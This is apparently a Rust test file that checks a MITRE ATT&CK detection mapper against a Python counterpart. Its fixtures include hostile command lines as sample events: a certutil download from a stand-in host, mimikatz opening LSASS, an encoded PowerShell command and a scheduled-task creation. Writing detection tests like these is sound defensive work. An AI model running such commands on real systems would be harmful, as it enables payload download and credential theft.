use std::path::PathBuf;

use sentineltwin_analytics_bridge::{
    AnalyticsBridgePool, MitreEvaluateRequest, PROVISIONAL_MAX_CONCURRENT_CALLS,
};
use sentineltwin_detection::MitreMapper;
use serde_json::{json, Value};

fn repo_root() -> PathBuf {
    PathBuf::from(env!("CARGO_MANIFEST_DIR"))
        .parent()
        .unwrap()
        .parent()
        .unwrap()
        .to_path_buf()
}

struct ParityCase {
    name: &'static str,
    event_data: Value,
    behavioral_signals: Vec<String>,
    recent_connection_history: Vec<Value>,
}

#[tokio::test]
async fn golden_parity_all_11_mitre_techniques_and_edge_cases() {
    let pool = AnalyticsBridgePool::new(repo_root(), PROVISIONAL_MAX_CONCURRENT_CALLS).unwrap();

    let cases = vec![
        ParityCase {
            name: "T1059.001 PowerShell -EncodedCommand",
            event_data: json!({
                "id": "e1",
                "event_id": 4688,
                "process_name": "powershell.exe",
                "command_line": "powershell.exe -EncodedCommand SQBFAFgA"
            }),
            behavioral_signals: vec![],
            recent_connection_history: vec![],
        },
        ParityCase {
            name: "T1059.003 cmd.exe + certutil",
            event_data: json!({
                "event_id": 1,
                "details": {
                    "Image": "C:\\Windows\\System32\\cmd.exe",
                    "CommandLine": "cmd.exe /c certutil -urlcache -f http://x/y"
                }
            }),
            behavioral_signals: vec![],
            recent_connection_history: vec![],
        },
        ParityCase {
            name: "T1003.001 Sysmon_10 LSASS 0x1010",
            event_data: json!({
                "event_type": "Sysmon_10",
                "details": {
                    "process_name": "mimikatz.exe",
                    "TargetImage": "C:\\Windows\\System32\\lsass.exe",
                    "GrantedAccess": "0x1010"
                }
            }),
            behavioral_signals: vec![],
            recent_connection_history: vec![],
        },
        ParityCase {
            name: "T1543.003 Event_7045 Service Creation",
            event_data: json!({
                "event_id": "Event_7045",
                "details": "New service installed"
            }),
            behavioral_signals: vec![],
            recent_connection_history: vec![],
        },
        ParityCase {
            name: "T1070.001 Event 1102 Audit Log Cleared",
            event_data: json!({ "event_id": 1102 }),
            behavioral_signals: vec![],
            recent_connection_history: vec![],
        },
        ParityCase {
            name: "T1046 Port Scan Behavioral Signal",
            event_data: json!({ "event_id": 3 }),
            behavioral_signals: vec!["PORT_SCAN_DETECTED".to_string()],
            recent_connection_history: vec![],
        },
        ParityCase {
            name: "T1046 5 Unique Connection Targets",
            event_data: json!({ "event_id": 3 }),
            behavioral_signals: vec![],
            recent_connection_history: vec![
                json!({"dest_ip": "10.0.0.1", "dest_port": 22}),
                json!({"dest_ip": "10.0.0.2", "dest_port": 22}),
                json!({"dest_ip": "10.0.0.3", "dest_port": 22}),
                json!({"dest_ip": "10.0.0.4", "dest_port": 22}),
                json!({"dest_ip": "10.0.0.5", "dest_port": 22}),
            ],
        },
        ParityCase {
            name: "T1046 Negative: 4 Unique Connection Targets",
            event_data: json!({ "event_id": 3 }),
            behavioral_signals: vec![],
            recent_connection_history: vec![
                json!({"dest_ip": "10.0.0.1", "dest_port": 22}),
                json!({"dest_ip": "10.0.0.2", "dest_port": 22}),
                json!({"dest_ip": "10.0.0.3", "dest_port": 22}),
                json!({"dest_ip": "10.0.0.4", "dest_port": 22}),
            ],
        },
        ParityCase {
            name: "T1082 systeminfo.exe",
            event_data: json!({
                "event_id": 4688,
                "process_name": "systeminfo.exe",
                "command_line": "systeminfo.exe"
            }),
            behavioral_signals: vec![],
            recent_connection_history: vec![],
        },
        ParityCase {
            name: "T1082 Negative: whoami.exe excluded",
            event_data: json!({
                "event_id": 4688,
                "process_name": "whoami.exe",
                "command_line": "whoami.exe /all"
            }),
            behavioral_signals: vec![],
            recent_connection_history: vec![],
        },
        ParityCase {
            name: "T1041 High Outbound to Non-Standard Port",
            event_data: json!({
                "event_id": 3,
                "details": {
                    "bytes_sent": 6000000,
                    "destination_port": 4444
                }
            }),
            behavioral_signals: vec![],
            recent_connection_history: vec![],
        },
        ParityCase {
            name: "T1041 Negative: High Outbound to 443",
            event_data: json!({
                "event_id": 3,
                "details": {
                    "bytes_sent": 6000000,
                    "destination_port": 443
                }
            }),
            behavioral_signals: vec![],
            recent_connection_history: vec![],
        },
        ParityCase {
            name: "T1053.005 Event 4698 Scheduled Task",
            event_data: json!({ "event_id": 4698 }),
            behavioral_signals: vec![],
            recent_connection_history: vec![],
        },
        ParityCase {
            name: "T1136.001 Event 4720 Account Created",
            event_data: json!({ "event_id": 4720 }),
            behavioral_signals: vec![],
            recent_connection_history: vec![],
        },
        ParityCase {
            name: "T1098 Event 4732 Group Membership",
            event_data: json!({ "event_id": 4732 }),
            behavioral_signals: vec![],
            recent_connection_history: vec![],
        },
        ParityCase {
            name: "Benign 4624 Logon",
            event_data: json!({
                "event_id": 4624,
                "process_name": "winlogon.exe",
                "command_line": ""
            }),
            behavioral_signals: vec![],
            recent_connection_history: vec![],
        },
    ];

    for case in cases {
        let rust_res = MitreMapper::evaluate(
            &case.event_data,
            &case.behavioral_signals,
            &case.recent_connection_history,
        );
        let py_res = pool
            .evaluate_mitre(MitreEvaluateRequest {
                event_data: case.event_data,
                behavioral_signals: case.behavioral_signals,
                recent_connection_history: case.recent_connection_history,
            })
            .await
            .unwrap_or_else(|e| panic!("PyO3 failed on '{}': {e}", case.name));

        match (rust_res, py_res) {
            (Some(r), Some(p)) => {
                assert_eq!(r.technique_id, p.technique_id, "case: {}", case.name);
                assert_eq!(r.technique_name, p.technique_name, "case: {}", case.name);
                assert_eq!(r.tactic, p.tactic, "case: {}", case.name);
                assert_eq!(r.confidence, p.confidence, "case: {}", case.name);
            }
            (None, None) => {}
            (r, p) => panic!(
                "Parity mismatch on '{}': rust={:?}, python={:?}",
                case.name, r, p
            ),
        }
    }
}

#[test]
fn schtasks_query_not_misclassified_as_persistence() {
    let query_event = serde_json::json!({
        "event_type": "process_start",
        "process_name": "schtasks.exe",
        "command_line": "schtasks /query /fo LIST /v"
    });
    assert!(
        MitreMapper::evaluate(&query_event, &[], &[]).is_none(),
        "read-only schtasks /query must not trigger T1053.005"
    );

    let create_event = serde_json::json!({
        "event_type": "process_start",
        "process_name": "schtasks.exe",
        "command_line": "schtasks /create /tn Updater /tr C:\\temp\\run.exe /sc daily"
    });
    let matched = MitreMapper::evaluate(&create_event, &[], &[])
        .expect("schtasks /create must still trigger T1053.005");
    assert_eq!(matched.technique_id, "T1053.005");
}
